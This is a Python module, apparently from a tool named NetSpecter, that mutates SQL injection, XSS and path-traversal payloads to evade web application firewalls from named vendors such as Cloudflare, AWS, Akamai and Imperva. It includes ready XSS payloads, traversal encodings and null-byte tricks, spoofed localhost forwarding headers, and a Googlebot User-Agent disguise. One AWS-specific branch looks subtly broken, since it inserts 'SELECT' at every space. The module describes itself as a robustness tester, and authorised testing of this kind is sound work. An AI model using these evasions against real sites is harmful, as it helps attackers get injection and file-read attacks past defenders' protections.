"""
NetSpecter Intelligent WAF/IPS Evasion & Payload Mutation Engine.
Generates dynamic lexical, structural, and transport mutations to evaluate
perimeter shield robustness against SQLi, XSS, and LFI bypass techniques.
"""

from __future__ import annotations

import re
from enum import StrEnum
from urllib.parse import quote


class WafMutationProfile(StrEnum):
    """Targeted WAF evasion profile matching recognized perimeter solutions."""

    GENERIC = "generic"
    CLOUDFLARE = "cloudflare"
    AWS_WAF = "aws_waf"
    AKAMAI = "akamai"
    MODSECURITY = "modsecurity"
    IMPERVA = "imperva"


class WafEvasionTechnique(StrEnum):
    """Categorization of applied mutation and obfuscation techniques."""

    DOUBLE_URL_ENCODE = "double_url_encode"
    UNICODE_OVERLONG = "unicode_overlong"
    SQL_INLINE_COMMENTS = "sql_inline_comments"
    SQL_CASE_RANDOMIZE = "sql_case_randomize"
    SQL_SPACE_SUBSTITUTION = "sql_space_substitution"
    SQL_HEX_ENCODING = "sql_hex_encoding"
    XSS_TAG_PADDING = "xss_tag_padding"
    XSS_CASE_RANDOMIZE = "xss_case_randomize"
    XSS_HTML_ENTITIES = "xss_html_entities"
    XSS_FOCUS_EVENTS = "xss_focus_events"
    LFI_NESTED_TRAVERSAL = "lfi_nested_traversal"
    LFI_ENCODED_SLASH = "lfi_encoded_slash"
    LFI_NULL_OR_SEMICOLON = "lfi_null_or_semicolon"
    HEADER_SPOOF_IP = "header_spoof_ip"
    HEADER_BENIGN_USER_AGENT = "header_benign_user_agent"


class WafPayloadMutator:
    """Enterprise payload mutator applying WAF/IPS evasion transformations."""

    BENIGN_USER_AGENTS = [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    ]

    @staticmethod
    def _randomize_case(text: str) -> str:
        """Alternate character cases to defeat simple case-sensitive regex."""
        return "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(text))

    @classmethod
    def mutate_sqli(
        cls,
        payload: str,
        profile: WafMutationProfile | str | None = None,
    ) -> list[str]:
        """
        Produce obfuscated variants of an SQL injection payload.
        Techniques: inline comments, space alternatives, case flipping, double encoding.
        """
        mutations: set[str] = {payload}
        profile_str = (
            profile.value if isinstance(profile, WafMutationProfile) else str(profile or "")
        ).lower()

        # 1. Inline SQL Comment Splitting: "UNION SELECT" -> "UNION/**/SELECT"
        commented = re.sub(r"\s+", "/**/", payload)
        if commented != payload:
            mutations.add(commented)
            mutations.add(re.sub(r"\s+", "/*!--+*/", payload))

        # 2. Case Alternation for SQL keywords
        case_varied = re.sub(
            r"\b(SELECT|UNION|AND|OR|WHERE|FROM|INSERT|UPDATE|DELETE|SLEEP|BENCHMARK|ORDER BY)\b",
            lambda m: cls._randomize_case(m.group(0)),
            payload,
            flags=re.IGNORECASE,
        )
        if case_varied != payload:
            mutations.add(case_varied)

        # 3. Space Substitutions (%09 Tab, %0a Newline, +)
        mutations.add(payload.replace(" ", "%09"))
        mutations.add(payload.replace(" ", "+"))
        if "cloudflare" in profile_str or "modsecurity" in profile_str:
            mutations.add(payload.replace(" ", "%0a"))

        # 4. Parenthetical Grouping for conditions: 1=1 -> (1)=(1)
        parenthesized = re.sub(r"(\d+)=(\d+)", r"(\1)=(\2)", payload)
        if parenthesized != payload:
            mutations.add(parenthesized)

        # 5. Double URL Encode for special characters
        single_enc = quote(payload, safe="")
        double_enc = quote(single_enc, safe="")
        mutations.add(double_enc)

        # 6. Specific WAF Profile Nuances
        if "aws" in profile_str:
            # AWS WAF often normalizes comments but stumbles on nested comments
            mutations.add(
                payload.replace(" ", "/*!50000SELECT*//*!50000*/")
                if "SELECT" in payload.upper()
                else payload.replace(" ", "/*#*/")
            )

        return [m for m in mutations if m]

    @classmethod
    def mutate_xss(
        cls,
        payload: str,
        profile: WafMutationProfile | str | None = None,
    ) -> list[str]:
        """
        Produce obfuscated variants of a Cross-Site Scripting (XSS) payload.
        Techniques: tag whitespace padding, slash separators, case randomization, entities.
        """
        mutations: set[str] = {payload}
        profile_str = (
            profile.value if isinstance(profile, WafMutationProfile) else str(profile or "")
        ).lower()

        # 1. Case Alternation for tags & handlers: <script> -> <sCrIpt>
        case_tag = re.sub(
            r"<(script|img|svg|iframe|body|input|a)\b",
            lambda m: f"<{cls._randomize_case(m.group(1))}",
            payload,
            flags=re.IGNORECASE,
        )
        case_handler = re.sub(
            r"\b(onerror|onload|onfocus|onclick|onmouseover)\b",
            lambda m: cls._randomize_case(m.group(0)),
            case_tag,
            flags=re.IGNORECASE,
        )
        mutations.add(case_handler)

        # 2. Tag Padding with Slashes: <svg onload=...> -> <svg/onload=...>
        slashed = re.sub(r"<([a-zA-Z0-9]+)\s+", r"<\1/", payload)
        if slashed != payload:
            mutations.add(slashed)

        # 3. Alternative Execution Sinks (confirm, prompt, top['al'+'ert'])
        if "alert(" in payload:
            mutations.add(payload.replace("alert(", "confirm("))
            mutations.add(payload.replace("alert(", "prompt("))
            mutations.add(payload.replace("alert(", "top['al'+'ert']("))

        # 4. Event Handler Variations (autofocus onfocus)
        if "<script>" not in payload.lower():
            mutations.add("<input autofocus onfocus=alert(1)>")
            mutations.add("<svg/onload=alert`1`>")

        # 5. Double URL Encoding
        mutations.add(quote(quote(payload, safe=""), safe=""))

        # 6. Cloudflare / Imperva special entity variations
        if "cloudflare" in profile_str or "imperva" in profile_str:
            mutations.add("<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;(1)>")

        return [m for m in mutations if m]

    @classmethod
    def mutate_lfi(
        cls,
        payload: str,
        profile: WafMutationProfile | str | None = None,
    ) -> list[str]:
        """
        Produce obfuscated variants of Local File Inclusion / Path Traversal payloads.
        Techniques: nested dots/slashes, encoded slashes, overlong UTF-8, null byte truncation.
        """
        mutations: set[str] = {payload}
        profile_str = (
            profile.value if isinstance(profile, WafMutationProfile) else str(profile or "")
        ).lower()

        # 1. Nested Traversal: ../ -> ....// (defeats non-recursive replace)
        nested = payload.replace("../", "....//").replace("..\\", "....\\\\")
        mutations.add(nested)

        # 2. Single & Double URL-Encoded Slashes
        enc_slash = payload.replace("/", "%2f").replace("\\", "%5c")
        mutations.add(enc_slash)
        mutations.add(payload.replace("/", "%252f").replace("\\", "%255c"))

        # 3. Overlong UTF-8 Slashes (%c0%af, %c1%9c)
        utf8_slash = payload.replace("/", "%c0%af").replace("\\", "%c1%9c")
        mutations.add(utf8_slash)

        # 4. Path Normalization Bypasses (/./ and //)
        normalized = payload.replace("../", "..;/").replace("/etc/", "/./etc/./")
        mutations.add(normalized)

        # 5. Null Byte / Semicolon Truncation (PHP legacy / reverse proxy bypass)
        if not payload.endswith("%00"):
            mutations.add(f"{payload}%00.png")
            mutations.add(f"{payload};.png")

        # 6. Provider-Specific Traversal Evasions
        if "cloudflare" in profile_str or "aws" in profile_str:
            mutations.add(payload.replace("../", "..%c0%af"))
            mutations.add(payload.replace("../", "..%255c"))

        return [m for m in mutations if m]

    @classmethod
    def generate_bypass_headers(
        cls,
        base_headers: dict[str, str] | None = None,
        profile: WafMutationProfile | str | None = None,
    ) -> dict[str, str]:
        """
        Generate HTTP headers spoofing internal proxy / localhost origins to bypass
        IP-based perimeter blocks and GeoIP restrictions.
        """
        headers = dict(base_headers or {})
        profile_str = (
            profile.value if isinstance(profile, WafMutationProfile) else str(profile or "")
        ).lower()

        # Standard reverse-proxy origin spoofing
        headers.setdefault("X-Forwarded-For", "127.0.0.1")
        headers.setdefault("X-Real-IP", "127.0.0.1")
        headers.setdefault("X-Originating-IP", "127.0.0.1")
        headers.setdefault("X-Remote-IP", "127.0.0.1")
        headers.setdefault("X-Client-IP", "127.0.0.1")
        headers.setdefault("X-Forwarded-Host", "localhost")

        # Provider-specific headers
        if "cloudflare" in profile_str:
            headers.setdefault("CF-Connecting-IP", "127.0.0.1")
            headers.setdefault("True-Client-IP", "127.0.0.1")
        elif "akamai" in profile_str:
            headers.setdefault("True-Client-IP", "127.0.0.1")
            headers.setdefault("Akamai-Origin-Hop", "1")
        elif "aws" in profile_str:
            headers.setdefault("X-Amzn-Trace-Id", "Root=1-00000000-000000000000000000000000")

        # Benign crawler User-Agent to avoid aggressive JS challenges
        if "User-Agent" not in headers:
            headers["User-Agent"] = cls.BENIGN_USER_AGENTS[0]

        return headers

    @classmethod
    def resolve_profile_from_waf_name(cls, detected_waf: str | None) -> WafMutationProfile:
        """Map identified WAF fingerprint to corresponding mutation profile."""
        if not detected_waf:
            return WafMutationProfile.GENERIC

        waf_lower = detected_waf.lower()
        if "cloudflare" in waf_lower:
            return WafMutationProfile.CLOUDFLARE
        if "aws" in waf_lower or "amazon" in waf_lower:
            return WafMutationProfile.AWS_WAF
        if "akamai" in waf_lower:
            return WafMutationProfile.AKAMAI
        if "modsecurity" in waf_lower or "owasp" in waf_lower:
            return WafMutationProfile.MODSECURITY
        if "imperva" in waf_lower or "incapsula" in waf_lower:
            return WafMutationProfile.IMPERVA

        return WafMutationProfile.GENERIC
